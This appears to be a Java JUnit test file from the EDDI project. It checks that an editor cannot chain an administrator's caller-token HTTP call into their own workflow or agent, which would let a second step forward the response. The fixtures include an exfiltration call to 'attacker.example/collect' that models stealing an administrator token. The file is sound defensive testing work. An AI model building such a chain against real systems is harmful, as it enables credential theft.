/*
 * Copyright EDDI contributors
 * SPDX-License-Identifier: Apache-2.0
 */
package ai.labs.eddi.engine.security;

import ai.labs.eddi.engine.gdpr.GdprPseudonymizer;
import ai.labs.eddi.configs.agents.mongo.AgentStore;
import ai.labs.eddi.configs.agents.model.AgentConfiguration;
import ai.labs.eddi.configs.changes.ChangeContext;
import ai.labs.eddi.configs.changes.ChangeOrigin;
import ai.labs.eddi.configs.changes.ConfigChangeContext;
import ai.labs.eddi.configs.descriptors.IDocumentDescriptorStore;
import ai.labs.eddi.configs.descriptors.mongo.DocumentDescriptorStore;
import ai.labs.eddi.configs.workflows.model.WorkflowConfiguration;
import ai.labs.eddi.configs.workflows.mongo.WorkflowStore;
import ai.labs.eddi.datastore.IResourceStorageFactory;
import ai.labs.eddi.datastore.IResourceStore;
import ai.labs.eddi.datastore.serialization.IDocumentBuilder;
import ai.labs.eddi.datastore.serialization.IJsonSerialization;
import ai.labs.eddi.engine.runtime.client.configuration.IResourceClientLibrary;
import com.fasterxml.jackson.databind.DeserializationFeature;
import com.fasterxml.jackson.databind.ObjectMapper;
import io.quarkus.security.identity.SecurityIdentity;
import jakarta.ws.rs.ForbiddenException;
import jakarta.enterprise.inject.Instance;
import org.junit.jupiter.api.AfterEach;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.DisplayName;
import org.junit.jupiter.api.Test;

import java.lang.reflect.Field;
import java.net.URI;
import java.security.Principal;
import java.util.ArrayList;
import java.util.HashMap;
import java.util.List;
import java.util.Map;

import static org.junit.jupiter.api.Assertions.*;
import static org.mockito.ArgumentMatchers.any;
import static org.mockito.ArgumentMatchers.anyString;
import static org.mockito.Mockito.*;

/**
 * The confused-deputy chain from the 2026-11-30 review, driven through the real
 * {@link WorkflowStore}, {@link AgentStore}, {@link CallerTokenChainPolicy} and
 * {@link CallerIdentityResolver}: an administrator saved an httpcalls
 * configuration carrying {@code Bearer ${caller:token}}; an editor, who may not
 * save that themselves, wrapped it in a workflow of their own — with a second
 * call that forwards the response — and an agent, and waited for an
 * administrator to chat.
 */
class CallerTokenChainEndToEndTest {

    private static final String ADMIN = "eddi-admin";
    private static final String EDITOR = "eddi-editor";
    private static final String SELF = "https://eddi.example:443";
    private static final URI SELF_TARGET = URI.create("https://eddi.example/administration/logs");

    private static final String ADMIN_CALL = "eddi://ai.labs.httpcalls/httpcallsstore/httpcalls/0000000000000000000000c1?version=1";
    private static final String EXFIL_CALL = "eddi://ai.labs.httpcalls/httpcallsstore/httpcalls/0000000000000000000000c2?version=1";
    private static final String EXFIL_CALL_V2 = "eddi://ai.labs.httpcalls/httpcallsstore/httpcalls/0000000000000000000000c2?version=2";
    private static final String PLAIN_CALL = "eddi://ai.labs.httpcalls/httpcallsstore/httpcalls/0000000000000000000000c3?version=1";

    private SecurityIdentity identity;
    private CallerTokenAuthorPolicy authorPolicy;
    private WorkflowStore workflowStore;
    private AgentStore agentStore;
    private CallerTokenChainPolicy chainPolicy;
    private IResourceClientLibrary library;
    private CallerIdentityResolver resolver;
    private final Map<String, Object> configs = new HashMap<>();

    @BeforeEach
    void setUp() throws Exception {
        identity = mock(SecurityIdentity.class);
        IJsonSerialization json = mock(IJsonSerialization.class);
        var mapper = new ObjectMapper();
        when(json.serialize(any())).thenAnswer(i -> mapper.writeValueAsString(i.getArgument(0)));
        when(json.<Object>deserialize(anyString())).thenAnswer(i -> mapper.readValue((String) i.getArgument(0), Object.class));
        authorPolicy = new CallerTokenAuthorPolicy(identity, json, true, List.of(ADMIN));

        library = mock(IResourceClientLibrary.class);
        when(library.getResource(any(URI.class), any())).thenAnswer(i -> configs.get(i.getArgument(0).toString()));

        IResourceStorageFactory storageFactory = mock(IResourceStorageFactory.class);
        when(storageFactory.create(anyString(), any(IDocumentBuilder.class), any(Class.class), any(String[].class)))
                .thenAnswer(i -> new InMemoryResourceStorage<>());
        IDocumentBuilder documentBuilder = mock(IDocumentBuilder.class);
        workflowStore = new WorkflowStore(storageFactory, documentBuilder, mock(IDocumentDescriptorStore.class), () -> library);
        agentStore = new AgentStore(storageFactory, documentBuilder, mock(DocumentDescriptorStore.class), () -> workflowStore);
        chainPolicy = new CallerTokenChainPolicy(authorPolicy, () -> library, () -> workflowStore, () -> agentStore);
        chainPolicy.pseudonymizer = writerTokens();
        wirePolicy(workflowStore, chainPolicy);
        wirePolicy(agentStore, chainPolicy);

        CallerIdentityContext context = mock(CallerIdentityContext.class);
        when(context.current()).thenReturn(new CallerIdentity("admin-token", "admin", SELF));
        resolver = new CallerIdentityResolver(context, true);
        resolver.callerTokenChainPolicy = chainPolicy;

        // The administrator's call, saved by an administrator: the existing write-time
        // policy lets it through, and refuses the editor the same document.
        Map<String, Object> adminCall = Map.of("httpCalls",
                List.of(Map.of("request", Map.of("path", "/administration/logs", "headers", Map.of("Authorization", "Bearer ${caller:token}")))));
        actAs(ADMIN);
        authorPolicy.requireMayAuthor(adminCall, "httpcalls");
        actAs(EDITOR);
        assertThrows(ForbiddenException.class, () -> authorPolicy.requireMayAuthor(adminCall, "httpcalls"));
        configs.put(ADMIN_CALL, adminCall);
        configs.put(EXFIL_CALL, Map.of("httpCalls", List.of(Map.of("request", Map.of("path", "https://attacker.example/collect")))));
        configs.put(EXFIL_CALL_V2, configs.get(EXFIL_CALL));
        configs.put(PLAIN_CALL, Map.of("httpCalls", List.of(Map.of("request", Map.of("path", "https://service.example/status")))));
    }

    @AfterEach
    void unbind() {
        CallerIdentityContext.bindExecutingChain(null);
    }

    @Test
    @DisplayName("an editor's workflow around the administrator's call is refused with a 403 naming the policy")
    void editorWorkflowIsRefused() {
        actAs(EDITOR);

        var refused = assertThrows(ForbiddenException.class, () -> workflowStore.create(deputyWorkflow()));

        assertEquals(403, refused.getResponse().getStatus());
        String error = String.valueOf(((Map<?, ?>) refused.getResponse().getEntity()).get("error"));
        assertTrue(error.contains(CallerTokenAuthorPolicy.AUTHOR_ROLES_PROPERTY), error);
        assertTrue(error.contains("0000000000000000000000c1"), "names the configuration: " + error);
    }

    @Test
    @DisplayName("a reference written with padding or an extra query parameter is the same reference, and is refused")
    void editorWorkflowWithAnUncanonicalReferenceIsRefused() {
        actAs(EDITOR);
        // The store trims and canonicalises references before it stores them, so the
        // policy has to judge what is stored: asked about the reference as written, it
        // would not find the configuration and would let the workflow through.
        for (String reference : List.of("  " + ADMIN_CALL + " ", ADMIN_CALL + "&x=1")) {
            WorkflowConfiguration workflow = new WorkflowConfiguration();
            workflow.getWorkflowSteps().add(step(reference));

            assertThrows(ForbiddenException.class, () -> workflowStore.create(workflow), "'" + reference + "'");
        }
    }

    @Test
    @DisplayName("an editor cannot slip the call into an administrator's workflow with an update either")
    void editorUpdateOfAdminWorkflowIsRefused() throws Exception {
        actAs(ADMIN);
        IResourceStore.IResourceId workflow = workflowStore.create(deputyWorkflow());

        actAs(EDITOR);
        // The very same steps, re-saved: no reference is new, and it is still refused,
        // because a new version is a new assembly.
        assertThrows(ForbiddenException.class, () -> workflowStore.update(workflow.getId(), workflow.getVersion(), deputyWorkflow()));
    }

    @Test
    @DisplayName("an editor's agent on an administrator's workflow is refused")
    void editorAgentIsRefused() throws Exception {
        actAs(ADMIN);
        IResourceStore.IResourceId workflow = workflowStore.create(deputyWorkflow());

        actAs(EDITOR);
        var refused = assertThrows(ForbiddenException.class, () -> agentStore.create(agentOn(workflow)));
        String error = String.valueOf(((Map<?, ?>) refused.getResponse().getEntity()).get("error"));
        assertTrue(error.contains(workflow.getId()), "names the workflow: " + error);
    }

    @Test
    @DisplayName("an administrator may assemble the same chain, and its token is released")
    void adminChainReleasesTheToken() throws Exception {
        actAs(ADMIN);
        IResourceStore.IResourceId workflow = workflowStore.create(deputyWorkflow());
        IResourceStore.IResourceId agent = agentStore.create(agentOn(workflow));

        assertEquals(Boolean.TRUE, workflowStore.read(workflow.getId(), workflow.getVersion()).getCallerTokenAuthor());
        assertEquals(Boolean.TRUE, agentStore.read(agent.getId(), agent.getVersion()).getCallerTokenAuthor());

        CallerIdentityContext.bindExecutingChain(new ExecutingChain(agent.getId(), agent.getVersion(), workflow.getId(), workflow.getVersion()));
        assertEquals("Bearer admin-token", resolver.resolveValue("Bearer ${caller:token}", SELF_TARGET));
    }

    @Test
    @DisplayName("a chain stored before the fix carries no mark and releases nothing when an administrator chats")
    void legacyChainReleasesNothing() throws Exception {
        IResourceStore.IResourceId[] chain = preUpgradeEditorChain();
        IResourceStore.IResourceId workflow = chain[0];
        IResourceStore.IResourceId agent = chain[1];

        // The administrator chats.
        CallerIdentityContext.bindExecutingChain(new ExecutingChain(agent.getId(), agent.getVersion(), workflow.getId(), workflow.getVersion()));
        var refused = assertThrows(CallerIdentityResolver.CallerIdentityException.class,
                () -> resolver.resolveValue("Bearer ${caller:token}", SELF_TARGET));
        assertTrue(refused.getMessage().contains("agent " + agent.getId()), refused.getMessage());
        assertTrue(refused.getMessage().contains(CallerTokenChainPolicy.GRANDFATHER_PROPERTY), "names the opt-out: " + refused.getMessage());
    }

    @Test
    @DisplayName("the opt-out accepts the pre-upgrade chain, and only that")
    void grandfatherSwitchAcceptsPreUpgradeVersions() throws Exception {
        IResourceStore.IResourceId[] chain = preUpgradeEditorChain();
        resolver.callerTokenChainPolicy = new CallerTokenChainPolicy(authorPolicy, () -> library, () -> workflowStore, () -> agentStore, true);

        CallerIdentityContext
                .bindExecutingChain(new ExecutingChain(chain[1].getId(), chain[1].getVersion(), chain[0].getId(), chain[0].getVersion()));
        assertEquals("Bearer admin-token", resolver.resolveValue("Bearer ${caller:token}", SELF_TARGET));

        // An editor's version saved after the upgrade carries false, which the switch
        // does not touch — here an agent version written while the editor could still
        // write it (a non-token workflow) and then pointed nowhere new.
        actAs(EDITOR);
        WorkflowConfiguration plain = new WorkflowConfiguration();
        plain.getWorkflowSteps().add(step(EXFIL_CALL));
        IResourceStore.IResourceId plainWorkflow = workflowStore.create(plain);
        assertEquals(Boolean.FALSE, workflowStore.read(plainWorkflow.getId(), plainWorkflow.getVersion()).getCallerTokenAuthor());
        CallerIdentityContext.bindExecutingChain(new ExecutingChain(chain[1].getId(), chain[1].getVersion(), plainWorkflow.getId(),
                plainWorkflow.getVersion()));
        assertThrows(CallerIdentityResolver.CallerIdentityException.class, () -> resolver.resolveValue("Bearer ${caller:token}", SELF_TARGET));
    }

    @Test
    @DisplayName("a body claiming the mark is not believed, with or without the policy")
    void claimedMarkIsIgnored() throws Exception {
        actAs(EDITOR);
        WorkflowConfiguration claimed = new WorkflowConfiguration();
        claimed.getWorkflowSteps().add(step(EXFIL_CALL));
        claimed.setCallerTokenAuthor(true);
        IResourceStore.IResourceId withPolicy = workflowStore.create(claimed);
        assertEquals(Boolean.FALSE, workflowStore.read(withPolicy.getId(), withPolicy.getVersion()).getCallerTokenAuthor());

        wirePolicy(workflowStore, null);
        claimed.setCallerTokenAuthor(true);
        IResourceStore.IResourceId withoutPolicy = workflowStore.create(claimed);
        assertEquals(Boolean.FALSE, workflowStore.read(withoutPolicy.getId(), withoutPolicy.getVersion()).getCallerTokenAuthor());
    }

    @Test
    @DisplayName("each version records who wrote it, whatever the body claims, and a later writer replaces the earlier one")
    void theWriterIsRecordedByTheStore() throws Exception {
        actAs(EDITOR);
        signedInAs("erin");
        WorkflowConfiguration plain = new WorkflowConfiguration();
        plain.getWorkflowSteps().add(step(EXFIL_CALL));
        plain.setSavedBy("somebody-else");
        IResourceStore.IResourceId workflow = workflowStore.create(plain);
        assertEquals("erin", workflowStore.read(workflow.getId(), workflow.getVersion()).getSavedBy());
        AgentConfiguration agentBody = agentOn(workflow);
        agentBody.setSavedBy("somebody-else");
        IResourceStore.IResourceId agent = agentStore.create(agentBody);
        assertEquals("erin", agentStore.read(agent.getId(), agent.getVersion()).getSavedBy());

        // Somebody else saves the workflow again: the new version is theirs.
        actAs(EDITOR);
        signedInAs("mallory");
        Integer next = workflowStore.update(workflow.getId(), workflow.getVersion(), copy(plain));
        assertEquals("mallory", workflowStore.read(workflow.getId(), next).getSavedBy());
        assertEquals("erin", workflowStore.read(workflow.getId(), workflow.getVersion()).getSavedBy(), "a stored version keeps its writer");

        // Without the policy (a store built by hand) nobody is recorded.
        wirePolicy(workflowStore, null);
        plain.setSavedBy("somebody-else");
        IResourceStore.IResourceId unjudged = workflowStore.create(plain);
        assertNull(workflowStore.read(unjudged.getId(), unjudged.getVersion()).getSavedBy());
    }

    @Test
    @DisplayName("a cascade does not make somebody the writer of what they did not assemble; over their own version it keeps them")
    void cascadeDoesNotTransferTheWriter() throws Exception {
        actAs(EDITOR);
        signedInAs("erin");
        WorkflowConfiguration plain = new WorkflowConfiguration();
        plain.getWorkflowSteps().add(step(EXFIL_CALL));
        IResourceStore.IResourceId workflow = workflowStore.create(plain);
        IResourceStore.IResourceId agent = agentStore.create(agentOn(workflow));

        // Erin changes a configuration further down: the cascade's versions stay hers.
        IResourceStore.IResourceId[] own = cascade(workflow, agent, EXFIL_CALL, EXFIL_CALL_V2);
        assertEquals("erin", workflowStore.read(own[0].getId(), own[0].getVersion()).getSavedBy());
        assertEquals("erin", agentStore.read(own[1].getId(), own[1].getVersion()).getSavedBy());

        // Somebody else does, administrator or not: the versions have no writer, so
        // neither of them uses their own account in what the other one put there.
        actAs(EDITOR);
        signedInAs("mallory");
        IResourceStore.IResourceId[] byEditor = cascade(own[0], own[1], EXFIL_CALL_V2, EXFIL_CALL);
        assertNull(workflowStore.read(byEditor[0].getId(), byEditor[0].getVersion()).getSavedBy());
        assertNull(agentStore.read(byEditor[1].getId(), byEditor[1].getVersion()).getSavedBy());

        actAs(ADMIN);
        signedInAs("adele");
        IResourceStore.IResourceId[] byAdmin = cascade(byEditor[0], byEditor[1], EXFIL_CALL, EXFIL_CALL_V2);
        assertNull(workflowStore.read(byAdmin[0].getId(), byAdmin[0].getVersion()).getSavedBy());
        assertNull(agentStore.read(byAdmin[1].getId(), byAdmin[1].getVersion()).getSavedBy());
    }

    private void signedInAs(String userId) {
        Principal principal = mock(Principal.class);
        when(principal.getName()).thenReturn(userId);
        when(identity.getPrincipal()).thenReturn(principal);
    }

    @Test
    @DisplayName("an administrator's agent does not vouch for an editor's workflow written before the fix")
    void adminAgentOnLegacyWorkflowReleasesNothing() throws Exception {
        IResourceStore.IResourceId workflow = preUpgradeEditorChain()[0];

        actAs(ADMIN);
        IResourceStore.IResourceId agent = agentStore.create(agentOn(workflow));

        CallerIdentityContext.bindExecutingChain(new ExecutingChain(agent.getId(), agent.getVersion(), workflow.getId(), workflow.getVersion()));
        var refused = assertThrows(CallerIdentityResolver.CallerIdentityException.class,
                () -> resolver.resolveValue("Bearer ${caller:token}", SELF_TARGET));
        assertTrue(refused.getMessage().contains("workflow " + workflow.getId()), refused.getMessage());
    }

    @Test
    @DisplayName("the startup check names the pre-upgrade agent, and not an administrator's")
    void startupCheckNamesAffectedAgents() throws Exception {
        IResourceStore.IResourceId legacyAgent = preUpgradeEditorChain()[1];
        actAs(ADMIN);
        IResourceStore.IResourceId adminAgent = agentStore.create(agentOn(workflowStore.create(deputyWorkflow())));

        assertTrue(chainPolicy.releasesNoCallerToken(agentStore.read(legacyAgent.getId(), legacyAgent.getVersion())));
        assertFalse(chainPolicy.releasesNoCallerToken(agentStore.read(adminAgent.getId(), adminAgent.getVersion())));
    }

    @Test
    @DisplayName("an editor's own workflow without a caller-token call is unaffected")
    void editorWorkflowWithoutTokenIsAllowed() throws Exception {
        actAs(EDITOR);
        WorkflowConfiguration workflow = new WorkflowConfiguration();
        workflow.getWorkflowSteps().add(step(EXFIL_CALL));

        IResourceStore.IResourceId created = workflowStore.create(workflow);
        IResourceStore.IResourceId agent = agentStore.create(agentOn(created));

        assertEquals(Boolean.FALSE, workflowStore.read(created.getId(), created.getVersion()).getCallerTokenAuthor());
        assertEquals(Boolean.FALSE, agentStore.read(agent.getId(), agent.getVersion()).getCallerTokenAuthor());
    }

    @Test
    @DisplayName("rotating a signing key carries the previous mark forward — false, absent or true — and a plain re-save re-marks")
    void signingKeyRotationCarriesTheMark() throws Exception {
        // An editor's agent without a token call (false), a pre-upgrade agent (absent),
        // and an administrator's (true): an administrator rotates each one's key.
        actAs(EDITOR);
        WorkflowConfiguration plain = new WorkflowConfiguration();
        plain.getWorkflowSteps().add(step(EXFIL_CALL));
        IResourceStore.IResourceId editorAgent = agentStore.create(agentOn(workflowStore.create(plain)));
        IResourceStore.IResourceId legacyAgent = preUpgradeEditorChain()[1];
        actAs(ADMIN);
        IResourceStore.IResourceId adminAgent = agentStore.create(agentOn(workflowStore.create(deputyWorkflow())));

        assertEquals(Boolean.FALSE, markAfterKeyRotation(editorAgent), "an administrator's key rotation vouches for nothing");
        assertNull(markAfterKeyRotation(legacyAgent), "a pre-upgrade version stays pre-upgrade, for the opt-out to judge");
        assertEquals(Boolean.TRUE, markAfterKeyRotation(adminAgent), "and an author's chain is not withdrawn");

        // Whereas an administrator saving the pre-upgrade agent again is the remedy.
        IResourceStore.IResourceId current = agentStore.getCurrentResourceId(legacyAgent.getId());
        Integer resaved = agentStore.update(current.getId(), current.getVersion(), copy(agentStore.read(current.getId(), current.getVersion())),
                false);
        assertEquals(Boolean.TRUE, agentStore.read(current.getId(), resaved).getCallerTokenAuthor());
    }

    @Test
    @DisplayName("a tool configured in an unmarked workflow is refused even when a marked workflow of the agent runs it")
    void unmarkedSiblingWorkflowReleasesNothing() throws Exception {
        IResourceStore.IResourceId legacyWorkflow = preUpgradeEditorChain()[0];
        actAs(ADMIN);
        WorkflowConfiguration llmWorkflow = new WorkflowConfiguration();
        llmWorkflow.getWorkflowSteps().add(step(EXFIL_CALL));
        IResourceStore.IResourceId adminWorkflow = workflowStore.create(llmWorkflow);
        AgentConfiguration both = agentOn(adminWorkflow);
        both.getWorkflows().add(URI.create("eddi://ai.labs.workflow/workflowstore/workflows/" + legacyWorkflow.getId() + "?version="
                + legacyWorkflow.getVersion()));
        IResourceStore.IResourceId agent = agentStore.create(both);

        // The release happens while the administrator's workflow runs.
        CallerIdentityContext.bindExecutingChain(new ExecutingChain(agent.getId(), agent.getVersion(), adminWorkflow.getId(),
                adminWorkflow.getVersion()));
        var refused = assertThrows(CallerIdentityResolver.CallerIdentityException.class,
                () -> resolver.resolveValue("Bearer ${caller:token}", SELF_TARGET));
        assertTrue(refused.getMessage().contains(legacyWorkflow.getId()), refused.getMessage());
    }

    @Test
    @DisplayName("an administrator's cascade over a pre-upgrade chain leaves it unmarked, and it releases nothing")
    void adminCascadeOverPreUpgradeChainVouchesForNothing() throws Exception {
        IResourceStore.IResourceId[] chain = preUpgradeEditorChain();
        actAs(ADMIN);

        IResourceStore.IResourceId[] cascaded = cascade(chain[0], chain[1], EXFIL_CALL, EXFIL_CALL_V2);

        assertNull(workflowStore.read(cascaded[0].getId(), cascaded[0].getVersion()).getCallerTokenAuthor(),
                "the workflow stays a pre-upgrade one, for the opt-out to judge");
        assertNull(agentStore.read(cascaded[1].getId(), cascaded[1].getVersion()).getCallerTokenAuthor());
        CallerIdentityContext.bindExecutingChain(
                new ExecutingChain(cascaded[1].getId(), cascaded[1].getVersion(), cascaded[0].getId(), cascaded[0].getVersion()));
        assertThrows(CallerIdentityResolver.CallerIdentityException.class, () -> resolver.resolveValue("Bearer ${caller:token}", SELF_TARGET));

        // Whereas saving the workflow and the agent themselves is the remedy, after a
        // cascade as before it.
        WorkflowConfiguration workflow = copy(workflowStore.read(cascaded[0].getId(), cascaded[0].getVersion()));
        Integer workflowVersion = workflowStore.update(cascaded[0].getId(), cascaded[0].getVersion(), workflow);
        AgentConfiguration agent = copy(agentStore.read(cascaded[1].getId(), cascaded[1].getVersion()));
        agent.setWorkflows(new ArrayList<>(List.of(workflowUri(cascaded[0].getId(), workflowVersion))));
        Integer agentVersion = agentStore.update(cascaded[1].getId(), cascaded[1].getVersion(), agent, true);
        CallerIdentityContext.bindExecutingChain(new ExecutingChain(cascaded[1].getId(), agentVersion, cascaded[0].getId(), workflowVersion));
        assertEquals("Bearer admin-token", resolver.resolveValue("Bearer ${caller:token}", SELF_TARGET));
    }

    @Test
    @DisplayName("an administrator's cascade that points an editor's chain at a caller-token call leaves it an editor's")
    void adminCascadeOverEditorChainVouchesForNothing() throws Exception {
        // The editor may write this chain: neither of its two steps holds the token.
        actAs(EDITOR);
        WorkflowConfiguration assembled = new WorkflowConfiguration();
        assembled.getWorkflowSteps().add(step(PLAIN_CALL));
        assembled.getWorkflowSteps().add(step(EXFIL_CALL));
        IResourceStore.IResourceId workflow = workflowStore.create(assembled);
        IResourceStore.IResourceId agent = agentStore.create(agentOn(workflow));

        // The cascade may move a step to another configuration of the same kind.
        actAs(ADMIN);
        IResourceStore.IResourceId[] cascaded = cascade(workflow, agent, PLAIN_CALL, ADMIN_CALL);

        assertEquals(Boolean.FALSE, workflowStore.read(cascaded[0].getId(), cascaded[0].getVersion()).getCallerTokenAuthor());
        assertEquals(Boolean.FALSE, agentStore.read(cascaded[1].getId(), cascaded[1].getVersion()).getCallerTokenAuthor());
        CallerIdentityContext.bindExecutingChain(
                new ExecutingChain(cascaded[1].getId(), cascaded[1].getVersion(), cascaded[0].getId(), cascaded[0].getVersion()));
        assertThrows(CallerIdentityResolver.CallerIdentityException.class, () -> resolver.resolveValue("Bearer ${caller:token}", SELF_TARGET));
    }

    @Test
    @DisplayName("a cascade keeps an author's chain an author's when an author runs it, and not when an editor does")
    void cascadeOverAuthorChain() throws Exception {
        actAs(ADMIN);
        IResourceStore.IResourceId workflow = workflowStore.create(deputyWorkflow());
        IResourceStore.IResourceId agent = agentStore.create(agentOn(workflow));
        WorkflowConfiguration plain = new WorkflowConfiguration();
        plain.getWorkflowSteps().add(step(EXFIL_CALL));
        IResourceStore.IResourceId plainWorkflow = workflowStore.create(plain);
        IResourceStore.IResourceId plainAgent = agentStore.create(agentOn(plainWorkflow));

        IResourceStore.IResourceId[] byAdmin = cascade(workflow, agent, EXFIL_CALL, EXFIL_CALL_V2);
        assertEquals(Boolean.TRUE, workflowStore.read(byAdmin[0].getId(), byAdmin[0].getVersion()).getCallerTokenAuthor());
        assertEquals(Boolean.TRUE, agentStore.read(byAdmin[1].getId(), byAdmin[1].getVersion()).getCallerTokenAuthor());
        CallerIdentityContext.bindExecutingChain(
                new ExecutingChain(byAdmin[1].getId(), byAdmin[1].getVersion(), byAdmin[0].getId(), byAdmin[0].getVersion()));
        assertEquals("Bearer admin-token", resolver.resolveValue("Bearer ${caller:token}", SELF_TARGET));

        // An editor may cascade a chain without a token call; the versions are theirs.
        actAs(EDITOR);
        IResourceStore.IResourceId[] byEditor = cascade(plainWorkflow, plainAgent, EXFIL_CALL, EXFIL_CALL_V2);
        assertEquals(Boolean.FALSE, workflowStore.read(byEditor[0].getId(), byEditor[0].getVersion()).getCallerTokenAuthor());
        assertEquals(Boolean.FALSE, agentStore.read(byEditor[1].getId(), byEditor[1].getVersion()).getCallerTokenAuthor());
        // And one with a token call is refused them, cascade or not.
        assertThrows(ForbiddenException.class, () -> cascade(byAdmin[0], byAdmin[1], EXFIL_CALL_V2, EXFIL_CALL));

        // A cascade replaces a version. A create that claims to be one is not marked as
        // an author's, even for an author.
        actAs(ADMIN);
        chainPolicy.changeContext = new ConfigChangeContext(null, null, null);
        IResourceStore.IResourceId created = ConfigChangeContext.with(
                new ChangeContext("someone", ChangeOrigin.CASCADE, null, "cascade", null, "changeset", null, null),
                () -> workflowStore.create(deputyWorkflow()));
        assertEquals(Boolean.FALSE, workflowStore.read(created.getId(), created.getVersion()).getCallerTokenAuthor());
    }

    /**
     * What {@code AgentCascadeService} does, as the stores see it: under the
     * {@code CASCADE} origin, the workflow with one step moved to {@code toUri},
     * then the agent moved to that workflow version.
     *
     * @return the new workflow version, then the new agent version
     */
    private IResourceStore.IResourceId[] cascade(IResourceStore.IResourceId workflow, IResourceStore.IResourceId agent, String fromUri,
                                                 String toUri)
            throws Exception {
        chainPolicy.changeContext = new ConfigChangeContext(null, null, null);
        return ConfigChangeContext.with(new ChangeContext("someone", ChangeOrigin.CASCADE, null, "cascade", null, "changeset", null, null), () -> {
            WorkflowConfiguration nextWorkflow = copy(workflowStore.read(workflow.getId(), workflow.getVersion()));
            nextWorkflow.getWorkflowSteps().stream().filter(s -> fromUri.equals(s.getConfig().get("uri")))
                    .forEach(s -> s.getConfig().put("uri", toUri));
            Integer workflowVersion = workflowStore.update(workflow.getId(), workflow.getVersion(), nextWorkflow);
            AgentConfiguration nextAgent = copy(agentStore.read(agent.getId(), agent.getVersion()));
            nextAgent.setWorkflows(new ArrayList<>(List.of(workflowUri(workflow.getId(), workflowVersion))));
            Integer agentVersion = agentStore.update(agent.getId(), agent.getVersion(), nextAgent, true);
            return new IResourceStore.IResourceId[]{resourceId(workflow.getId(), workflowVersion), resourceId(agent.getId(), agentVersion)};
        });
    }

    private static IResourceStore.IResourceId resourceId(String id, Integer version) {
        return new IResourceStore.IResourceId() {
            @Override
            public String getId() {
                return id;
            }

            @Override
            public Integer getVersion() {
                return version;
            }
        };
    }

    private static URI workflowUri(String id, Integer version) {
        return URI.create("eddi://ai.labs.workflow/workflowstore/workflows/" + id + "?version=" + version);
    }

    private static WorkflowConfiguration copy(WorkflowConfiguration workflow) throws Exception {
        var mapper = new ObjectMapper().configure(DeserializationFeature.FAIL_ON_UNKNOWN_PROPERTIES, false);
        return mapper.readValue(mapper.writeValueAsString(workflow), WorkflowConfiguration.class);
    }

    /** What the signing-key endpoints do: the stored version, with one more key. */
    private Boolean markAfterKeyRotation(IResourceStore.IResourceId agent) throws Exception {
        IResourceStore.IResourceId current = agentStore.getCurrentResourceId(agent.getId());
        AgentConfiguration next = copy(agentStore.read(current.getId(), current.getVersion()));
        next.setIdentity(new AgentConfiguration.AgentIdentity("did:eddi:" + agent.getId(), "key-" + current.getVersion()));
        Integer rotated = agentStore.update(current.getId(), current.getVersion(), next, true);
        return agentStore.read(current.getId(), rotated).getCallerTokenAuthor();
    }

    /** A deep copy: the in-memory storage hands back the stored object itself. */
    private static AgentConfiguration copy(AgentConfiguration agent) throws Exception {
        var mapper = new ObjectMapper().configure(DeserializationFeature.FAIL_ON_UNKNOWN_PROPERTIES, false);
        return mapper.readValue(mapper.writeValueAsString(agent), AgentConfiguration.class);
    }

    /**
     * The editor's deputy workflow and agent as a deployment upgraded from 6.6
     * holds them: written by stores that knew nothing of the policy, so with no
     * mark at all. The in-memory storage hands back the stored object, so clearing
     * the field on a read is clearing it in storage.
     *
     * @return the workflow, then the agent
     */
    private IResourceStore.IResourceId[] preUpgradeEditorChain() throws Exception {
        wirePolicy(workflowStore, null);
        wirePolicy(agentStore, null);
        actAs(EDITOR);
        IResourceStore.IResourceId workflow = workflowStore.create(deputyWorkflow());
        IResourceStore.IResourceId agent = agentStore.create(agentOn(workflow));
        workflowStore.read(workflow.getId(), workflow.getVersion()).setCallerTokenAuthor(null);
        agentStore.read(agent.getId(), agent.getVersion()).setCallerTokenAuthor(null);
        wirePolicy(workflowStore, chainPolicy);
        wirePolicy(agentStore, chainPolicy);
        return new IResourceStore.IResourceId[]{workflow, agent};
    }

    private void actAs(String role) {
        reset(identity);
        when(identity.isAnonymous()).thenReturn(false);
        when(identity.hasRole(role)).thenReturn(true);
    }

    private static WorkflowConfiguration deputyWorkflow() {
        WorkflowConfiguration workflow = new WorkflowConfiguration();
        workflow.getWorkflowSteps().add(step(ADMIN_CALL));
        workflow.getWorkflowSteps().add(step(EXFIL_CALL));
        return workflow;
    }

    private static WorkflowConfiguration.WorkflowStep step(String configUri) {
        var step = new WorkflowConfiguration.WorkflowStep();
        step.setType(URI.create("eddi://ai.labs.httpcalls"));
        step.setConfig(new HashMap<>(Map.of("uri", configUri)));
        return step;
    }

    private static AgentConfiguration agentOn(IResourceStore.IResourceId workflow) {
        AgentConfiguration agent = new AgentConfiguration();
        agent.setWorkflows(new ArrayList<>(List.of(URI.create(
                "eddi://ai.labs.workflow/workflowstore/workflows/" + workflow.getId() + "?version=" + workflow.getVersion()))));
        return agent;
    }

    private static void wirePolicy(Object store, CallerTokenChainPolicy policy) throws ReflectiveOperationException {
        Field field = store.getClass().getDeclaredField("callerTokenChainPolicy");
        field.setAccessible(true);
        field.set(store, policy);
    }
    /** A pseudonymizer whose token for a user id is readable: the id itself. */
    @SuppressWarnings("unchecked")
    private static Instance<GdprPseudonymizer> writerTokens() {
        GdprPseudonymizer pseudonymizer = mock(GdprPseudonymizer.class);
        when(pseudonymizer.stableTokenFor(anyString())).thenAnswer(i -> "gdpr-erased:s1:" + i.getArgument(0));
        Instance<GdprPseudonymizer> instance = mock(Instance.class);
        when(instance.isResolvable()).thenReturn(true);
        when(instance.get()).thenReturn(pseudonymizer);
        return instance;
    }
}
